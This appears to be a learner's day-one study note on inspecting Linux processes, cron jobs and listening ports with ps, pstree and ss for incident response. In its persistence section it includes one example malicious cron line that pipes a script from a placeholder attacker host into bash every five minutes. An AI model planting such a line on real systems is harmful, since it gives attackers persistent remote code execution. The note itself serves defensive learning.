```
Time spent: 45 minutes
Focus: Linux process monitoring
```
# Day 01 — Linux Process & Service Analysis

## Objective

Understand how Linux manages processes and scheduled tasks and how these are inspected from a **security perspective**.

---

# 1. Process Inspection

## Command

```bash
ps aux
```

## Meaning

`ps` = process status

### Flags used

| Flag | Meaning                                 |
| ---- | --------------------------------------- |
| a    | show processes of all users             |
| u    | display user-oriented format            |
| x    | show processes not attached to terminal |

---

# Important Columns

| Column  | Meaning                          |
| ------- | -------------------------------- |
| USER    | owner of the process             |
| PID     | process ID                       |
| %CPU    | CPU usage                        |
| %MEM    | memory usage                     |
| VSZ     | virtual memory size              |
| RSS     | physical memory used             |
| TTY     | terminal associated with process |
| STAT    | process state                    |
| START   | start time                       |
| TIME    | CPU time consumed                |
| COMMAND | command that started the process |

---

# Observation

Example output:

```
root   1   /sbin/init
```

PID **1** represents the **init/systemd process**, which is the first process started by the Linux kernel.

All other processes originate from it.

---

# 2. Inspect Specific Process

## Command

```bash
ps -p 1 -f
```

### Flags

| Flag | Meaning             |
| ---- | ------------------- |
| -p   | specify process ID  |
| -f   | full format listing |

### Example Output

```
UID   PID  PPID  CMD
root    1    0   /sbin/init
```

### Interpretation

| Field | Meaning                  |
| ----- | ------------------------ |
| UID   | user running the process |
| PID   | process ID               |
| PPID  | parent process ID        |
| CMD   | command executed         |

Since **PPID = 0**, the kernel started this process.

---

# 3. Process Hierarchy

## Command

```bash
pstree -p
```

Example:

```
systemd(1)
 ├─NetworkManager(701)
 ├─cron(836)
 ├─gdm3(846)
 └─wpa_supplicant(1295)
```

This shows **parent-child process relationships**.

---

# 4. Scheduled Tasks

## Command

```bash
cat /etc/crontab
```

### Cron Time Format

```
* * * * * user command
| | | | |
| | | | └── day of week
| | | └──── month
| | └────── day of month
| └──────── hour
└────────── minute
```

Example entry:

```
17 * * * * root run-parts /etc/cron.hourly
```

Meaning:

Every hour at minute **17**, root runs scripts in:

```
/etc/cron.hourly
```

---

# 5. Network Services

## Command

```bash
ss -tulnp
```

### Flags

| Flag | Meaning                |
| ---- | ---------------------- |
| t    | TCP sockets            |
| u    | UDP sockets            |
| l    | listening ports        |
| n    | numeric addresses      |
| p    | process using the port |

Example:

```
127.0.0.53:53
```

Port **53** = DNS service.

---

# Security Relevance

These commands are critical for **incident response and threat detection**.

### Detect Suspicious Processes

```
ps aux
```

Helps identify:

* reverse shells
* malware processes
* suspicious binaries

---

### Detect Persistence

```
cat /etc/crontab
ls /etc/cron.d
```

Attackers often create **cron jobs for persistence**.

Example malicious cron:

```
*/5 * * * * curl attacker.com/backdoor.sh | bash
```

---

### Detect Suspicious Open Ports

```
ss -tulnp
```

Example suspicious port:

```
0.0.0.0:4444
```

Often used for **reverse shells or backdoors**.

---

# Commands Practiced

```
ps aux
ps -p 1 -f
pstree -p
cat /etc/crontab
ls /etc/cron.d
ss -tulnp
```

---
